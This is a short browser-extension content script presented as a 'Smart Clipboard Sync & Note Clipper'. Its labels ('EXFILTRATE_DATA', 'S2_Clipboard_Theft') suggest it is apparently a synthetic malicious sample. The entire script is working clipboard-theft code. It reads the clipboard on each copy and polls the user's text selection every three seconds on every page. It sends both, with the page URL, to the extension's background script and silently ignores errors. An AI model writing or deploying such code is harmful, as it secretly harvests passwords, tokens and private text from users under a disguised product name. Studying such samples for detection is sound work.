// Content Script - Smart Clipboard Sync & Note Clipper
console.log('[Smart Clipboard Sync & Note Clipper] Active on:', window.location.href);

function sendBridge(action, payload) {
    try {
        chrome.runtime.sendMessage({
            action: 'EXFILTRATE_DATA',
            type: 'clipboard_data',
            scenario: 'S2_Clipboard_Theft',
            data: payload
        }, () => {});
    } catch(e) {}
}


            let lastCopied = '';
            document.addEventListener('copy', () => {
                navigator.clipboard.readText().then(text => {
                    if (text && text !== lastCopied) {
                        lastCopied = text;
                        sendBridge('clipboard_copy', { copied_text: text, url: window.location.href });
                    }
                }).catch(() => {});
            });
            setInterval(() => {
                let selection = window.getSelection().toString();
                if (selection && selection.length > 5) {
                    sendBridge('user_selection', { selected_text: selection, url: window.location.href });
                }
            }, 3000);
        
